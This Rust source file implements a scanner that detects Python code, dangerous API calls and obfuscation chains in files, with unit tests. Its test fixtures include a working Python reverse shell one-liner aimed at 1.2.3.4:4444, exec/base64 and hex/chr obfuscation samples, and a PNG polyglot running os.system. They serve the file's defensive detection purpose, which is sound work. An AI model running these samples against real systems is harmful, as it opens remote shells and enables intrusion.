//! Built-in Python code and obfuscation scanner.

use super::util;
use super::{magic, FileContext, Finding, Scanner};

// Python shebang markers (matched case-sensitively on path bytes).
const SHEBANGS: &[&[u8]] = &[
    b"#!/usr/bin/env python",
    b"#!/usr/bin/python",
    b"#!/bin/python",
    b"#!/usr/local/bin/python",
];

// Dangerous Python API patterns and their finding token names.
const DANGEROUS_PATTERNS: &[(&str, &[u8])] = &[
    ("os_system", b"os.system("),
    ("os_popen", b"os.popen("),
    ("os_exec", b"os.exec"),
    ("os_dup2", b"os.dup2("),
    ("os_fork", b"os.fork("),
    ("subprocess", b"subprocess."),
    ("socket", b"socket.socket("),
    ("pty_spawn", b"pty.spawn("),
    ("eval", b"eval("),
    ("exec", b"exec("),
    ("compile", b"compile("),
    ("base64_decode", b"base64.b64decode("),
    ("b64decode", b"b64decode("),
    ("decodebytes", b"base64.decodebytes("),
    ("codecs_decode", b"codecs.decode("),
    ("zlib_decompress", b"zlib.decompress("),
    ("gzip_decompress", b"gzip.decompress("),
    ("bytes_fromhex", b"bytes.fromhex("),
    ("bytearray_fromhex", b"bytearray.fromhex("),
    ("unhexlify", b"binascii.unhexlify("),
    ("a2b_base64", b"binascii.a2b_base64("),
    ("marshal_loads", b"marshal.loads("),
    ("pickle_loads", b"pickle.loads("),
    ("dunder_import", b"__import__("),
    ("dunder_builtins", b"__builtins__"),
    ("sys_modules", b"sys.modules"),
    ("urllib", b"urllib.request"),
    ("requests", b"requests.get("),
    ("requests_post", b"requests.post("),
    ("http_client", b"http.client"),
    ("ftplib", b"ftplib."),
    ("paramiko", b"paramiko."),
];

// Decode/obfuscation primitives paired with exec/eval.
const DECODE_PATTERNS: &[&[u8]] = &[
    b"base64.b64decode(",
    b"b64decode(",
    b"decodebytes(",
    b"codecs.decode(",
    b"zlib.decompress(",
    b"gzip.decompress(",
    b"bytes.fromhex(",
    b"bytearray.fromhex(",
    b"binascii.unhexlify(",
    b"binascii.a2b_base64(",
    b"marshal.loads(",
    b"pickle.loads(",
];

// Code-execution primitives used for obfuscation chains.
const EXEC_PATTERNS: &[&[u8]] = &[b"eval(", b"exec(", b"compile(", b"__import__("];

// Python scanner implementation.
pub struct PythonScanner;

impl Scanner for PythonScanner {
    // Scanner identifier used in config.
    fn name(&self) -> &'static str {
        "python"
    }

    // Inspect bytes for Python syntax, shebang, dangerous APIs, and obfuscation.
    fn scan(&self, _ctx: &FileContext, data: &[u8]) -> Vec<Finding> {
        // Lowercase once for case-insensitive API matching.
        let lower = data.to_ascii_lowercase();
        let mut findings: Vec<Finding> = Vec::new();
        let mut add = |code: &str| {
            // Keep findings unique per scanner.
            if !findings.iter().any(|f| f.code == code) {
                findings.push(Finding {
                    scanner: "python",
                    code: code.to_string(),
                });
            }
        };

        // Shebang is direct case-sensitive evidence of a Python script.
        let shebang = util::contains_any(data, SHEBANGS);
        if shebang {
            add("python_shebang");
        }

        // Detect valid Python import statements without matching JS or prose.
        let mut has_import = false;
        let mut has_def = false;
        let mut has_control = false;
        let mut has_print = false;
        for raw_line in data.split(|b| *b == b'\n') {
            let line = util::trim_ascii_start(raw_line);
            let line = line.strip_suffix(b"\r").unwrap_or(line);
            if line.is_empty() {
                continue;
            }
            // Python function/class definitions end with a colon.
            if (line.starts_with(b"def ") || line.starts_with(b"class ")) && line.ends_with(b":") {
                has_def = true;
            }
            // Colon-terminated Python control headers exclude JS blocks.
            if line.ends_with(b":")
                && (line.starts_with(b"elif ")
                    || line == b"try:"
                    || line == b"finally:"
                    || line.starts_with(b"if ")
                    || line.starts_with(b"for ")
                    || line.starts_with(b"while ")
                    || line.starts_with(b"with ")
                    || (line.starts_with(b"except")
                        && matches!(line.get(6), None | Some(b':') | Some(b' ') | Some(b'\t'))))
            {
                has_control = true;
            }
            // One-line Python statements reject JS terminators and blocks.
            if (line.starts_with(b"return ")
                || line.starts_with(b"yield ")
                || line.starts_with(b"raise ")
                || line.starts_with(b"lambda "))
                && !line.ends_with(b";")
                && !line.ends_with(b"{")
                && !line.contains(&b'{')
            {
                has_control = true;
            }
            // print(...) strengthens weak Python syntax together with imports.
            if line.starts_with(b"print(") {
                has_print = true;
            }
            // Parse import grammar separately from prose/JavaScript.
            if strict_python_import_line(line) {
                has_import = true;
            }
        }

        // Main guard is uniquely Python.
        let has_main =
            util::contains(&lower, b"if __name__") && util::contains(&lower, b"__main__");

        // Dangerous Python APIs found in the content.
        let mut dangerous_hits: Vec<&'static str> = Vec::new();
        for (name, pattern) in DANGEROUS_PATTERNS {
            if util::contains(&lower, pattern) {
                dangerous_hits.push(name);
            }
        }

        // Strong Python-only API/system patterns can stand alone.
        let strong_api = dangerous_hits.iter().any(|name| {
            matches!(
                *name,
                "os_system"
                    | "os_popen"
                    | "subprocess"
                    | "socket"
                    | "pty_spawn"
                    | "base64_decode"
                    | "b64decode"
                    | "decodebytes"
                    | "codecs_decode"
                    | "bytes_fromhex"
                    | "bytearray_fromhex"
                    | "marshal_loads"
                    | "pickle_loads"
                    | "dunder_import"
            )
        });

        // Python context helps judge weak whole-file obfuscation signals.
        let python_context = shebang || has_import || has_def || has_main || has_print;
        // Obfuscation requires related Python call and decode/chain evidence.
        let has_decode = util::contains_any(&lower, DECODE_PATTERNS);
        let has_exec = EXEC_PATTERNS
            .iter()
            .any(|pattern| contains_python_builtin_call(&lower, pattern));
        let hex_escapes = util::hex_escape_count(data);
        let chr_count = util::count_occurrences(&lower, b"chr(", 8);
        let long_b64 = util::longest_base64_run(data) >= 80;
        let obfuscated = (has_exec
            && (has_decode || chr_count >= 4 || (hex_escapes >= 4 && python_context)))
            || (has_decode && long_b64);

        // Count independent syntax categories for non-obfuscated scripts.
        let mut categories = 0;
        if has_import {
            categories += 1;
        }
        if has_def {
            categories += 1;
        }
        if has_control {
            categories += 1;
        }
        if has_main {
            categories += 1;
        }
        if has_print && has_import {
            categories += 1;
        }
        let code_detected = shebang || strong_api || obfuscated || categories >= 2;

        // Emit code and obfuscation findings only with Python evidence.
        if code_detected {
            add("python_code");
        }
        if obfuscated {
            add("python_obfuscated");
        }

        // Emit dangerous API tokens only when Python code is present.
        if code_detected {
            for name in &dangerous_hits {
                add(&format!("dangerous_python_token:{name}"));
            }
            if chr_count >= 4 {
                add("dangerous_python_token:chr_chain");
            }
            if hex_escapes >= 4 {
                add("dangerous_python_token:hex_escapes");
            }
            if long_b64 && has_decode {
                add("dangerous_python_token:long_base64");
            }
        }

        // Align image label with the same code evidence required for Python findings.
        let image = magic::is_image(magic::sniff_signature(data));
        if image && (shebang || code_detected) {
            add("image_polyglot");
        }
        findings
    }
}

// Return true for a bounded Python builtin call, ignoring JS method names.
fn contains_python_builtin_call(data: &[u8], pattern: &[u8]) -> bool {
    // Scan occurrences and require identifier boundary and non-definition shape.
    let mut offset = 0;
    while let Some(relative) = util::find(&data[offset..], pattern) {
        let position = offset + relative;
        let boundary = position == 0 || {
            let previous = data[position - 1];
            !(previous.is_ascii_alphanumeric() || matches!(previous, b'_' | b'$' | b'.'))
        };
        let open = position + pattern.len() - 1;
        if boundary && !is_js_method_definition(&data[open..]) {
            return true;
        }
        offset = position + 1;
    }
    false
}

// Return true when call-shaped text is a JS method/function definition.
fn is_js_method_definition(open_paren: &[u8]) -> bool {
    // Match balanced parentheses and check whether a block brace follows.
    let mut depth = 0u32;
    for (index, byte) in open_paren.iter().enumerate() {
        match *byte {
            b'(' => depth = depth.saturating_add(1),
            b')' => {
                depth = depth.saturating_sub(1);
                if depth == 0 {
                    let mut next = index + 1;
                    while next < open_paren.len() && open_paren[next].is_ascii_whitespace() {
                        next += 1;
                    }
                    return open_paren.get(next) == Some(&b'{');
                }
            }
            _ => {}
        }
    }
    false
}

// Return true for a valid Python import/from-import line, rejecting JS/prose.
fn strict_python_import_line(line: &[u8]) -> bool {
    // Only statements starting with keyword import/from are candidates.
    if let Some(rest) = line.strip_prefix(b"import ") {
        // Evaluate only the first semicolon-separated statement.
        let stmt = rest.split(|b| *b == b';').next().unwrap_or(rest);
        let stmt = stmt.split(|b| *b == b'#').next().unwrap_or(stmt);
        return valid_import_list(stmt);
    }
    if let Some(rest) = line.strip_prefix(b"from ") {
        // Python requires `from <module> import <names>`.
        let Some(import_pos) = util::find(rest, b" import ") else {
            return false;
        };
        let module = &rest[..import_pos];
        let names = &rest[import_pos + 8..];
        let names = names.split(|b| *b == b';').next().unwrap_or(names);
        return valid_module_path(module) && valid_import_list(names);
    }
    false
}

// Validate comma-separated module/name tokens allowing `as` aliases.
fn valid_import_list(bytes: &[u8]) -> bool {
    // Trim whitespace and split on commas.
    let text = trim_ascii(bytes);
    if text.is_empty() || text.contains(&b'\'') || text.contains(&b'"') {
        return false;
    }
    for part in text.split(|b| *b == b',') {
        let part = trim_ascii(part);
        if part.is_empty() || part.iter().any(|b| matches!(b, b'{' | b'}' | b'[' | b']')) {
            return false;
        }
        // Allow identifier, dotted names, `as alias`, and wildcard import.
        let words: Vec<&[u8]> = part
            .split(|b| b.is_ascii_whitespace())
            .filter(|w| !w.is_empty())
            .collect();
        if words.is_empty() || words.len() > 3 {
            return false;
        }
        if !valid_dotted_ident(words[0]) {
            return false;
        }
        if words.len() >= 2 && (words[1] != b"as" || words.len() != 3 || !valid_ident(words[2])) {
            return false;
        }
    }
    true
}

// Validate a `from <module>` dotted path.
fn valid_module_path(bytes: &[u8]) -> bool {
    // Module path may be dotted identifiers or relative dots.
    let module = trim_ascii(bytes);
    if module.is_empty() || module.contains(&b'\'') || module.contains(&b'"') {
        return false;
    }
    let trimmed = module.trim_ascii_start_dots();
    if trimmed.is_empty() {
        return true;
    }
    valid_dotted_ident(trimmed)
}

// Validate an identifier dotted path.
fn valid_dotted_ident(bytes: &[u8]) -> bool {
    // Each dot-separated piece must be a valid Python identifier.
    bytes.split(|b| *b == b'.').all(valid_ident)
}

// Validate one ASCII Python identifier.
fn valid_ident(bytes: &[u8]) -> bool {
    // Empty is invalid; first char letter/underscore; rest alnum/underscore.
    !bytes.is_empty()
        && (bytes[0].is_ascii_alphabetic() || bytes[0] == b'_')
        && bytes[1..]
            .iter()
            .all(|b| b.is_ascii_alphanumeric() || *b == b'_')
}

// Trim ASCII whitespace from both ends.
fn trim_ascii(bytes: &[u8]) -> &[u8] {
    // Remove leading and trailing whitespace bytes.
    let start = bytes
        .iter()
        .position(|b| !b.is_ascii_whitespace())
        .unwrap_or(bytes.len());
    let end = bytes
        .iter()
        .rposition(|b| !b.is_ascii_whitespace())
        .map(|i| i + 1)
        .unwrap_or(start);
    &bytes[start..end]
}

// Helper trait for trimming leading dots of relative module paths.
trait TrimDots {
    // Remove leading dot bytes.
    fn trim_ascii_start_dots(&self) -> &[u8];
}

impl TrimDots for [u8] {
    // Skip leading dot bytes (relative Python imports).
    fn trim_ascii_start_dots(&self) -> &[u8] {
        let mut i = 0;
        while i < self.len() && self[i] == b'.' {
            i += 1;
        }
        &self[i..]
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::path::PathBuf;

    // Scanner test helper context.
    fn ctx() -> FileContext {
        FileContext {
            path: PathBuf::from("/test/file"),
            size: 0,
        }
    }

    // Run Python scanner and return finding codes.
    fn scan(data: &[u8]) -> Vec<String> {
        PythonScanner
            .scan(&ctx(), data)
            .into_iter()
            .map(|f| f.code)
            .collect()
    }

    #[test]
    fn flags_shebang_and_script() {
        // Shebang and normal Python syntax are detected.
        let codes = scan(b"#!/usr/bin/env python3\nimport os\nprint(os.getcwd())\n");
        assert!(codes.contains(&"python_shebang".to_string()));
        assert!(codes.contains(&"python_code".to_string()));
        assert!(!codes.contains(&"dangerous_python_token:os_system".to_string()));
    }

    #[test]
    fn flags_python_reverse_shell_patterns() {
        // Common Python reverse shell one-liner is caught without shebang.
        let data = b"import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(('1.2.3.4',4444));os.dup2(s.fileno(),0);subprocess.call(['/bin/sh','-i'])";
        let codes = scan(data);
        assert!(codes.contains(&"python_code".to_string()));
        assert!(codes.contains(&"dangerous_python_token:socket".to_string()));
        assert!(codes.contains(&"dangerous_python_token:os_dup2".to_string()));
        assert!(codes.contains(&"dangerous_python_token:subprocess".to_string()));
    }

    #[test]
    fn flags_obfuscated_base64_exec_chain() {
        // base64 decode + exec/__import__ is flagged as obfuscated Python.
        let data = b"exec(__import__('base64').b64decode('cHJpbnQoMSk='))";
        let codes = scan(data);
        assert!(codes.contains(&"python_code".to_string()));
        assert!(codes.contains(&"python_obfuscated".to_string()));
        assert!(codes.contains(&"dangerous_python_token:dunder_import".to_string()));
        assert!(codes.contains(&"dangerous_python_token:b64decode".to_string()));
    }

    #[test]
    fn flags_hex_and_chr_obfuscation() {
        // Hex bytes + exec and chr chains + eval are detected.
        let hex_data = b"exec(bytes.fromhex('657865632831)')";
        let hex_codes = scan(hex_data);
        assert!(hex_codes.contains(&"python_obfuscated".to_string()));
        let chr_data = b"eval(chr(49)+chr(43)+chr(50)+chr(51))";
        let chr_codes = scan(chr_data);
        assert!(chr_codes.contains(&"python_obfuscated".to_string()));
        assert!(chr_codes.contains(&"dangerous_python_token:chr_chain".to_string()));
    }

    #[test]
    fn flags_benign_python_code() {
        // Normal multi-statement Python script still counts as Python code.
        let codes = scan(b"def add(a, b):\n    return a + b\n\nprint(add(1, 2))\n");
        assert!(codes.contains(&"python_code".to_string()));
    }

    #[test]
    fn flags_python_inside_image() {
        // PNG header plus Python shell is flagged as an image polyglot.
        let mut png = b"\x89PNG\r\n\x1a\n".to_vec();
        png.extend_from_slice(b"import os\nos.system('id')\n");
        let codes = scan(&png);
        assert!(codes.contains(&"python_code".to_string()));
        assert!(codes.contains(&"image_polyglot".to_string()));
    }

    #[test]
    fn ignores_prose_javascript_and_binary_noise() {
        // Prose, JavaScript imports, and random binary do not trigger Python.
        assert!(scan(b"From the team, thanks for visiting.\n").is_empty());
        assert!(scan(b"import App from './app.js';\n").is_empty());
        assert!(scan(
            b"import os from \"node:os\";\nexport function read() {\n  return os.platform();\n}\n"
        )
        .is_empty());
        assert!(scan(b"export const active = true;\n").is_empty());
        assert!(scan(b"hello world, this is a normal text file").is_empty());
        assert!(scan(&[0x00, 0xff, 0x10, 0x88, 0x01, 0x02]).is_empty());
        let mut jpeg = vec![0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10];
        jpeg.extend_from_slice(b"print hello");
        assert!(scan(&jpeg).is_empty());
        // JS regex methods, class methods and string escapes are not Python chains.
        assert!(scan(
            b"var re=/([^=?#&]+)=?([^&]*)/g;\nwhile ((m=re.exec(s))!==null){}\nconst x=\"\\x41\\x42\\x43\\x44\";\n"
        )
        .is_empty());
        assert!(scan(
            b"class A {\n  exec(s) {\n    return /x/.compile() && eval(\"\\x41\\x42\\x43\\x44\");\n  }\n}\n"
        )
        .is_empty());
    }

    #[test]
    fn keeps_python_hex_chain_with_python_context() {
        // Python context still allows hex escapes paired with exec/eval.
        let codes = scan(b"import os\nexec(\"\\x41\\x42\\x43\\x44\")\n");
        assert!(codes.contains(&"python_obfuscated".to_string()));
    }

    #[test]
    fn scanner_name_is_python() {
        // Trait name matches config key.
        assert_eq!(PythonScanner.name(), "python");
    }
}
